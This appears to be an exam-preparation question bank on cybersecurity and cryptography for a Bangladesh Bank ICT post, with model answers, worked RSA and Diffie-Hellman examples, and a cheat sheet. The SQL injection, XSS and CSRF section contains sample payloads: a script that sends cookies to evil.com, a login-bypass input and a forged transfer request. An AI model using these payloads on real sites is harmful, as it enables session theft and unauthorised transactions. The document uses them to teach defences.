# 🔐 Cyber Security & Cryptography: Written Question Bank for Bangladesh Bank AD (ICT)

> **Syllabus basis (from `wholesyllabus.png`, Topic 8):** CIA Triad, Authentication vs Authorization · Access Control · Symmetric vs Asymmetric Encryption · AES, DES, RSA · Hashing, SHA · Digital Signature, Digital Certificate · PKI, SSL/TLS · Firewall, IDS/IPS, VPN · Malware Types · Ransomware, Phishing, DoS/DDoS · SQL Injection, XSS, CSRF · MFA, Security Auditing
> (Reference texts: Stallings *Cryptography and Network Security*; Forouzan *Cryptography and Network Security*; Pfleeger *Security in Computing*; OWASP Top 10)
>
> **How to use:** Written-exam bank: Part B has full model answers, Part C is the night-before cheat sheet. This topic's MCQs (old Part A) now live in `Preliminary/ICT/07 - Cybersecurity, Secure Programming and Data Security/Security_MCQ.md`.
>
> ⭐ = very frequently asked  |  🧮 = numerical / trace problem (written exam favourite)  |  📜 = asked in a previous exam (source in brackets)

---

## 📑 Table of Contents

- [Part B: Written & Problem-Solving Questions](#part-b-written--problem-solving-questions)
- [Part C: Last-Minute Cheat Sheet](#part-c-last-minute-cheat-sheet)

---

# Part B: Written & Problem-Solving Questions

> 💡 **Written exam tip:** Draw a **sender → receiver diagram** for any digital signature / certificate / TLS answer. For RSA, show every step (choose p, q → n → φ(n) → e → d → encrypt → decrypt).

---

### Q1. ⭐⭐⭐ Explain the CIA triad with banking examples and threats.

| Principle | Meaning | Banking example | Threats | Controls |
|---|---|---|---|---|
| **Confidentiality** | Only authorized parties can read data | Customer account balances, card numbers | Eavesdropping, data breach, shoulder surfing | Encryption, access control, MFA, data masking |
| **Integrity** | Data is accurate and unaltered | A transfer of 5,000 Tk must not become 50,000 Tk | MITM tampering, SQLi, insider fraud | Hashing, digital signatures, MAC, checksums, maker-checker, audit logs |
| **Availability** | Systems/data accessible when needed | Internet banking & ATM 24/7 | DDoS, ransomware, hardware failure, disasters | Redundancy, backups, DR site, load balancing, anti-DDoS |

Additional: **Authenticity**, **Non-repudiation** (digital signatures prove a customer authorized a transaction), **Accountability** (logs, audit trails).

---

### Q2. ⭐⭐⭐ Differentiate Symmetric and Asymmetric encryption.

| Point | Symmetric | Asymmetric |
|---|---|---|
| Keys | One shared secret key | Key pair: public + private |
| Speed | Fast (suitable for bulk data) | Slow (100–1000× slower) |
| Key distribution | Hard (must be shared securely) | Easy (public key can be published) |
| Number of keys (n users) | n(n − 1)/2 | 2n |
| Services | Confidentiality | Confidentiality, key exchange, digital signature, non-repudiation |
| Key length (similar security) | 128 bits (AES) | 3072 bits (RSA) / 256 bits (ECC) |
| Examples | DES, 3DES, AES, Blowfish, RC4, ChaCha20 | RSA, Diffie-Hellman, ElGamal, DSA, ECC |

**In practice (hybrid):** asymmetric crypto exchanges a random symmetric session key, which then encrypts the data (TLS, PGP).

---

### Q3. ⭐⭐⭐ 🧮 RSA: Given p = 3, q = 11, e = 7, encrypt M = 5 and decrypt it.

**Key generation:**
1. n = p × q = 3 × 11 = **33**
2. φ(n) = (p − 1)(q − 1) = 2 × 10 = **20**
3. e = 7; check gcd(7, 20) = 1 ✔
4. d = e⁻¹ mod φ(n): find d with 7d ≡ 1 (mod 20). 7 × 3 = 21 ≡ 1 → **d = 3**

Public key = (e, n) = **(7, 33)**; Private key = (d, n) = **(3, 33)**.

**Encryption:** C = M^e mod n = 5⁷ mod 33
- 5² = 25
- 5⁴ = 25² = 625 mod 33 = 625 − 594 = 31
- 5⁷ = 5⁴ × 5² × 5 = 31 × 25 × 5 = 3875 mod 33: 33 × 117 = 3861 → 3875 − 3861 = **14**

**C = 14**

**Decryption:** M = C^d mod n = 14³ mod 33 = 2744 mod 33: 33 × 83 = 2739 → 2744 − 2739 = **5** ✔

**Signature (same keys):** S = M^d mod n; verify M = S^e mod n.

**Why secure:** knowing n = 33 an attacker needs p and q to compute φ(n) and d; for 2048-bit n, factoring is infeasible.

---

### Q4. ⭐⭐⭐ Explain how a digital signature works. How does it differ from a digital certificate?

```
SENDER (Alice)                                         RECEIVER (Bob)
Message M ──► Hash (SHA-256) ──► H(M)                  M ─► Hash ─► H1
                                  │                                     │
                                  ▼                                     ▼ compare
                    Encrypt with Alice's PRIVATE key          H2 ◄─ Decrypt S with Alice's
                                  │                                PUBLIC key
                                  ▼                                     ▲
                        Signature S ────────── M + S ──────────────────┘
```

- **H1 = H2** → message not altered (**integrity**), created by Alice (**authentication**), Alice cannot deny it (**non-repudiation**).
- Hashing first makes signing fast (sign a fixed-size digest, not the whole message).

| Point | Digital Signature | Digital Certificate |
|---|---|---|
| Purpose | Prove authenticity/integrity of a message | Bind a public key to an identity |
| Created by | Sender with own private key | Certificate Authority (CA) |
| Contains | Encrypted hash | Subject, public key, issuer, validity, serial, CA's signature |
| Standard | DSS (DSA, RSA-PSS, ECDSA) | X.509 |
| Question answered | "Did Alice sign this?" | "Is this really Alice's public key?" |

---

### Q5. ⭐⭐ Explain PKI and the SSL/TLS handshake.

**PKI components:** Certificate Authority (CA), Registration Authority (RA), certificates (X.509), certificate repository, revocation (CRL / OCSP), policies. **Chain of trust:** Root CA (self-signed, in browser/OS trust store) → Intermediate CA → Server certificate.

**TLS 1.2 handshake (RSA/ECDHE simplified):**
```
Client                                         Server
  │── ClientHello (versions, cipher suites, random) ──►│
  │◄── ServerHello (chosen suite, random) ─────────────│
  │◄── Certificate (server's X.509) ───────────────────│
  │◄── ServerKeyExchange (ECDHE params, signed) ───────│
  │◄── ServerHelloDone ────────────────────────────────│
  │ verify cert chain, hostname, expiry, revocation    │
  │── ClientKeyExchange (client ECDHE public) ────────►│
  │   both derive pre-master → master → session keys   │
  │── ChangeCipherSpec, Finished (encrypted) ─────────►│
  │◄── ChangeCipherSpec, Finished ─────────────────────│
  │═══════ Application data (AES-GCM, symmetric) ══════│
```

**TLS 1.3 improvements:** 1-RTT handshake (0-RTT resumption), only forward-secret (EC)DHE key exchange, removed weak ciphers (RC4, 3DES, SHA-1, static RSA), encrypts more of the handshake.

**Services:** server authentication (and optionally client), confidentiality, integrity.

---

### Q6. ⭐⭐⭐ Explain types of firewall. Differentiate Firewall, IDS and IPS.

| Firewall type | OSI layer | How it works | Pros / Cons |
|---|---|---|---|
| Packet filtering | L3/L4 | ACL on src/dst IP, port, protocol; stateless | Fast, cheap / no context, spoofable |
| Stateful inspection | L3/L4 | Tracks connection state table | Better security / more resources |
| Circuit-level gateway | L5 | Validates TCP/UDP sessions (SOCKS) | Hides internal network / no content check |
| Application proxy | L7 | Inspects application content | Deep inspection / slower |
| Next-Gen (NGFW) | L3–L7 | DPI, app awareness, IPS, user identity, TLS inspection | Comprehensive / costly |
| WAF | L7 (HTTP) | Blocks SQLi, XSS, etc. | Protects web apps |

| Point | Firewall | IDS | IPS |
|---|---|---|---|
| Function | Allow/deny traffic by rules | Detect & alert | Detect & block |
| Placement | Network perimeter, inline | Out-of-band (SPAN port/tap) | Inline |
| Action | Prevent | Passive | Active |
| Basis | Rules (IP, port, app) | Signatures / anomalies | Signatures / anomalies |
| Risk | Misconfiguration | Alert fatigue | False positives block legit traffic |

**Typical bank design:** Internet → edge router → external firewall → DMZ (web, mail) → internal firewall → IPS → core network; SIEM collecting logs.

---

### Q7. ⭐⭐ What is a VPN? Explain its types and protocols.

**VPN:** an encrypted tunnel over a public network giving confidentiality, integrity and authentication.

| Type | Use |
|---|---|
| **Remote-access VPN** | An employee's laptop connects to the bank network (SSL VPN or IPsec client) |
| **Site-to-site VPN** | Branch office network ↔ head office network over the Internet (IPsec tunnel mode) |

| Protocol | Notes |
|---|---|
| **IPsec** | L3; AH (integrity/auth) + ESP (encryption); transport vs tunnel mode; IKE for keys |
| **SSL/TLS VPN** | L4–7; browser-based or client; works through firewalls (443) |
| **WireGuard** | Modern, small code base, fast |
| PPTP | Obsolete, insecure |
| L2TP/IPsec | L2 tunnelling + IPsec encryption |

---

### Q8. ⭐⭐⭐ Explain SQL Injection, XSS and CSRF with prevention.

**(a) SQL Injection**
```sql
-- vulnerable code
query = "SELECT * FROM users WHERE user='" + u + "' AND pass='" + p + "'";
-- input u = admin' --
SELECT * FROM users WHERE user='admin' --' AND pass='x'   -- password check commented out
```
**Prevention:** prepared statements / parameterized queries, stored procedures (parameterized), input validation (allow-list), least-privilege DB accounts, error messages that reveal nothing, WAF.
```java
PreparedStatement ps = con.prepareStatement("SELECT * FROM users WHERE user=? AND pass=?");
ps.setString(1, u); ps.setString(2, p);
```

**(b) Cross-Site Scripting (XSS):** attacker's script runs in the victim's browser in the context of a trusted site.
```html
<!-- comment stored on the site -->
<script>fetch('https://evil.com/?c=' + document.cookie)</script>
```
Types: **Stored**, **Reflected** (in URL parameter), **DOM-based**. **Prevention:** context-aware output encoding (`&lt;script&gt;`), input validation, Content Security Policy, `HttpOnly` cookies, framework auto-escaping.

**(c) Cross-Site Request Forgery (CSRF):** a malicious site makes the victim's browser send an authenticated request to the bank.
```html
<img src="https://bank.com/transfer?to=attacker&amount=50000">
```
**Prevention:** unpredictable anti-CSRF token per form/session, `SameSite=Strict/Lax` cookies, re-authentication/OTP for transfers, use POST for state changes, verify Origin header.

| | SQLi | XSS | CSRF |
|---|---|---|---|
| Target | Database (server) | Other users' browsers | Logged-in user's session |
| Exploits | Unsanitized input in SQL | Unescaped output in HTML | Browser auto-sending cookies |
| Key defense | Parameterized queries | Output encoding, CSP | CSRF token, SameSite |

---

### Q9. ⭐⭐ Differentiate Virus, Worm, Trojan, Ransomware, Spyware, Rootkit.

| Malware | Replicates? | Needs host/user action? | Main effect | Example |
|---|---|---|---|---|
| **Virus** | Yes | Yes (attaches to file) | Corrupts files/system | ILOVEYOU (also worm), CIH |
| **Worm** | Yes, self-propagates over network | No | Consumes bandwidth, spreads payload | Morris, WannaCry, Conficker |
| **Trojan** | No | Yes (user installs disguised program) | Backdoor, data theft | Zeus (banking trojan), Emotet |
| **Ransomware** | Varies | Varies | Encrypts data, demands ransom | WannaCry, LockBit |
| **Spyware / Keylogger** | No | Usually | Steals info, records keystrokes | Pegasus |
| **Rootkit** | No | — | Hides attacker presence with high privilege | Sony BMG rootkit |
| **Adware** | No | — | Unwanted advertisements | — |
| **Logic bomb** | No | — | Triggers on date/condition | Insider sabotage |
| **Botnet** | Yes (via worm/trojan) | — | DDoS, spam via zombies | Mirai (IoT) |

**Defences:** anti-malware/EDR, patching, least privilege, email filtering, application allow-listing, user awareness training, offline backups.

---

### Q10. ⭐⭐ Explain DoS and DDoS attacks and mitigation.

**DoS:** a single source overwhelms a target. **DDoS:** many distributed sources (botnet), harder to block.

| Category | Examples |
|---|---|
| Volumetric | UDP flood, ICMP flood, DNS/NTP/memcached amplification |
| Protocol | SYN flood, Ping of Death, Smurf, fragmentation attacks |
| Application layer (L7) | HTTP GET/POST flood, Slowloris |

**SYN flood:** attacker sends many SYNs with spoofed IPs; server allocates half-open connections and waits for ACKs that never arrive → backlog full.

**Mitigation:** SYN cookies, rate limiting, ingress/egress filtering (BCP 38), blackholing/sinkholing, scrubbing centers / CDN (Cloudflare, Akamai), anycast, WAF for L7, over-provisioned bandwidth, incident response plan.

---

### Q11. ⭐⭐ What is MFA? Why is it important in banking?

**MFA:** authentication requiring ≥ 2 independent factor categories:

| Factor | Examples |
|---|---|
| Something you **know** | Password, PIN |
| Something you **have** | Smart card, hardware token, phone (OTP/TOTP app, push) |
| Something you **are** | Fingerprint, face, iris |
| (Somewhere you are / something you do) | Geolocation, typing pattern |

**Importance:** stolen or phished passwords alone are not enough; reduces account takeover; required by regulators for internet banking and high-value transactions (e.g. OTP for transfers, card + PIN at ATM = 2FA).

**Weaknesses:** SMS OTP vulnerable to SIM swap and real-time phishing; stronger options are FIDO2/WebAuthn hardware keys and push with number matching.

---

### Q12. ⭐ What is security auditing? What should a bank's IT audit cover?

**Security audit:** systematic, independent evaluation of an organization's information-system controls against policies and standards.

**Scope for a bank:**
- Access control review (user accounts, privileged access, segregation of duties, dormant accounts)
- Log management (audit trails retained, reviewed via SIEM)
- Network security (firewall rules, patch level, vulnerability scans, pen-test results)
- Change management and SDLC controls
- Backup, BCP and DR testing
- Physical security of data center
- Compliance: ISO/IEC 27001, PCI DSS (cards), SWIFT CSP, Bangladesh Bank ICT Security Guideline

**Types:** internal vs external; compliance vs technical; continuous auditing via automated tools.

---

### Q13. ⭐⭐⭐ 🧮 📜 Describe a man-in-the-middle attack on Diffie-Hellman key exchange in which the adversary generates two key pairs. How is it prevented? *(BB Assistant Programmer 2023 written)*

**Normal DH:** public p (prime) and g. Alice picks secret a and sends A = gᵃ mod p; Bob picks b and sends B = gᵇ mod p; both compute K = gᵃᵇ mod p.

**Attack:** Mallory sits on the path, picks **two secrets m₁ and m₂**, and replaces the exchanged values:

```
   Alice                         Mallory                           Bob
   A = g^a  ----- A ----------->  keeps A
                                  sends M1 = g^m1 --------------->  receives "Alice's" value
            <---- M2 = g^m2 ----  keeps B  <------------ B = g^b ---
   K1 = M2^a = g^(a*m2)           K1 = A^m2   (shares K1 with Alice)
                                  K2 = B^m1   (shares K2 with Bob)  K2 = M1^b = g^(b*m1)
```

**Numerical example (p = 23, g = 5; a = 6, b = 15, m₁ = 3, m₂ = 7):**\
A = 5⁶ mod 23 = 8 · B = 5¹⁵ mod 23 = 19 · M₁ = 5³ mod 23 = 10 · M₂ = 5⁷ mod 23 = 17\
Alice computes K₁ = 17⁶ mod 23 = **12**; Mallory computes 8⁷ mod 23 = **12** (same key with Alice).\
Bob computes K₂ = 10¹⁵ mod 23 = **5**; Mallory computes 19³ mod 23 = **5** (same key with Bob).\
Mallory decrypts each message with one key, reads or changes it, and re-encrypts it with the other. Neither victim notices. (Values computed by program.)

**Why it works:** plain DH gives **no authentication**; each party cannot tell whose public value it received.

**Prevention:**
- **Authenticated DH:** sign the DH public values with long-term private keys (station-to-station protocol).
- **Certificates/PKI:** as in **TLS** (DHE/ECDHE with a server certificate), the client verifies the signature over the server's DH value.
- Pre-shared keys or out-of-band fingerprint checks (e.g. "safety numbers" in messaging apps).

---

### Q14. ⭐⭐ 📜 Preserving confidentiality, integrity and availability restates the concern over interception, falsification, masquerade and denial of service. Explain how the first three relate to the last four. *(BB Assistant Programmer 2023 written)*

| Threat | Meaning | Goal attacked | Countermeasures |
|---|---|---|---|
| **Interception** | Unauthorised party **reads** data in transit or storage (eavesdropping, sniffing) | **Confidentiality** | Encryption (TLS, VPN, encryption at rest), access control |
| **Falsification (modification)** | Data is **altered** without authorisation (changing a transfer amount) | **Integrity** | Hashes, MACs, digital signatures, checksums, database constraints, audit trails |
| **Masquerade (fabrication)** | Attacker **pretends to be** a legitimate user/system and injects false data | **Integrity** (authenticity of origin) | Strong authentication, MFA, digital certificates, signatures |
| **Denial of service (interruption)** | Legitimate users **cannot access** the service | **Availability** | Redundancy, load balancing, anti-DDoS, rate limiting, backups, DR site |

**Summary:** interception → confidentiality; falsification and masquerade → integrity (and authenticity); denial of service → availability. Banking example: a SWIFT message read in transit (interception), changed beneficiary (falsification), sent with stolen operator credentials (masquerade, as in the 2016 heist), or the RTGS system flooded (DoS).

---

### Q15. ⭐⭐ 📜 A company wants to add end-to-end encryption to its messaging system. Which OSI layer is most suitable considering development time, maintainability and cost? Give reasons. *(BB Assistant Programmer 2023 written)*

**Answer: the application layer (Layer 7).**

| Reason | Explanation |
|---|---|
| **True end-to-end** | Only the application at each end sees the plaintext; data stays encrypted through every server, proxy and network device. Lower layers (TLS at layers 4–6, IPsec at layer 3) protect only hop to hop or host to host, so the message server can still read it |
| **Development time** | Mature libraries (e.g. libsodium, the Signal protocol, OpenPGP) can be called directly from the app |
| **Maintainability** | Updates ship with the application; no change to OS kernels, routers or network hardware |
| **Cost** | No new network equipment; works over any existing network and transport |
| **Platform independence** | The same code runs on Android, iOS, web and desktop clients |

**Why not other layers:**
- **Network layer (IPsec):** secures traffic between hosts/gateways, but the message is decrypted at the server; needs OS/network configuration.
- **Transport layer (TLS):** standard for client-server links, but it ends at the server (not end-to-end between users).
- **Data link/physical:** protect a single link only; needs special hardware.

In practice, use **TLS for transport security plus application-layer end-to-end encryption** for message content (defence in depth).

---

### Q16. ⭐⭐⭐ 📜 Short note: how AI and machine learning can mitigate cyber-attacks on the banking system. *(BB AD ICT 2025 written)*

**Problem:** banks face phishing, account takeover, malware/ransomware, card and MFS fraud, insider misuse and APTs. Rule- and signature-based tools miss **new** patterns and produce many false alarms.

**How AI/ML helps:**

| Use | How it works | Banking example |
|---|---|---|
| **Anomaly detection** | Unsupervised models learn normal behaviour and flag deviations | Unusual login time/location, abnormal SWIFT or RTGS message volume |
| **Fraud detection** | Supervised models (gradient boosting, neural networks) score each transaction in real time | Block a card or MFS transaction with a high fraud score |
| **Phishing and spam detection** | NLP classifies emails, SMS and URLs | Quarantine spoofed "Bangladesh Bank" emails |
| **Malware detection** | ML on file features and behaviour (EDR) | Detect new ransomware strains without a signature |
| **User and entity behaviour analytics (UEBA)** | Baselines for each user/device | Spot an insider downloading unusual customer data |
| **SOC automation (SOAR)** | ML triages and correlates SIEM alerts; AI assistants summarise incidents | Faster response, fewer false positives |
| **Biometrics and liveness** | Computer vision for face matching in e-KYC | Stop deepfake or photo spoofing |
| **Threat intelligence** | ML correlates indicators across sources | Predict and block attack campaigns |

**Benefits:** detects unknown (zero-day) patterns, works in real time on huge volumes, fewer false positives over time, frees analysts for complex cases.

**Limitations and risks:** needs quality labelled data; **adversarial attacks** and data poisoning; attackers also use AI (deepfake voices, AI-written phishing); "black-box" decisions need **explainability** for regulators and customers; model drift needs retraining; privacy of customer data.

**Conclusion:** AI/ML does not replace basic controls (patching, MFA, segmentation, staff awareness). Used with **human oversight** inside a defence-in-depth programme, it makes a bank's detection and response much faster and more accurate.

---

# Part C: Last-Minute Cheat Sheet

- **CIA:** Confidentiality (encryption), Integrity (hash, signature), Availability (redundancy). + Authenticity, Non-repudiation, Accountability.
- **AAA:** Authentication (who) → Authorization (what) → Accounting (logs).
- **Factors:** know / have / are. MFA = 2+ **different** categories.
- **Access control:** DAC (owner), MAC (labels; Bell-LaPadula = confidentiality, no read up/no write down; Biba = integrity), RBAC (roles), ABAC (attributes).
- **Principles:** least privilege, separation of duties, defense in depth, fail-safe defaults, need-to-know.
- **Symmetric keys for n users:** n(n − 1)/2. **Asymmetric:** 2n.
- **DES:** 64-bit block, 56-bit key, 16 rounds, Feistel. **3DES:** EDE, 168-bit (≈112 effective). **AES:** 128-bit block, 128/192/256 keys, 10/12/14 rounds, SPN (Rijndael).
- **Block cipher modes:** ECB (insecure, patterns), CBC (IV, chaining), CTR, GCM (authenticated encryption).
- **RSA:** n = pq, φ = (p − 1)(q − 1), gcd(e, φ) = 1, d = e⁻¹ mod φ; C = M^e mod n, M = C^d mod n. Security = factoring.
- **DH:** key exchange; discrete log; vulnerable to MITM without auth. **ECC:** short keys.
- **Confidential to Bob** → Bob's public key. **Sign** → sender's private key.
- **Hash sizes:** MD5 128, SHA-1 160, SHA-256 256, SHA-512 512. MD5 and SHA-1 broken.
- **Password storage:** salt + slow hash (bcrypt, scrypt, Argon2, PBKDF2).
- **MAC/HMAC:** integrity + authentication, no non-repudiation. **Digital signature:** + non-repudiation.
- **Certificate:** X.509, issued by CA, revocation via CRL/OCSP. Chain: Root → Intermediate → Leaf.
- **TLS:** asymmetric for key exchange/auth, symmetric for data. HTTPS port 443. TLS 1.3 = 1-RTT, PFS mandatory.
- **IPsec:** AH (auth only), ESP (encryption + auth); transport vs tunnel; IKE. Ports: IKE UDP 500/4500.
- **Firewall:** packet filter (stateless) → stateful → proxy (L7) → NGFW. WAF for web apps. DMZ hosts public servers.
- **IDS** detects (passive), **IPS** blocks (inline). Signature vs anomaly. False positive = false alarm; false negative = missed attack.
- **Malware:** virus (host file), worm (self-spreads), trojan (disguised), ransomware (encrypts), rootkit (hides), logic bomb (trigger), botnet (zombies).
- **Phishing family:** spear (targeted), whaling (executives), vishing (voice), smishing (SMS), pharming (DNS redirection).
- **DoS:** SYN flood (half-open), Smurf (ICMP broadcast), amplification (DNS/NTP). DDoS = botnet.
- **MITM:** ARP spoofing, rogue AP. **Replay:** use nonces/timestamps.
- **SQLi** → prepared statements. **XSS** (stored/reflected/DOM) → output encoding + CSP + HttpOnly. **CSRF** → tokens + SameSite.
- **OWASP Top 10 (2021):** A01 Broken Access Control, A02 Cryptographic Failures, A03 Injection.
- **Buffer overflow** → ASLR, DEP/NX, stack canaries.
- **Standards:** ISO/IEC 27001 (ISMS), PCI DSS (cards), NIST CSF (Identify, Protect, Detect, Respond, Recover).
- **Bangladesh Bank heist (Feb 2016):** ≈ USD 81 million stolen via fraudulent SWIFT messages; malware on bank systems; attributed to Lazarus group.
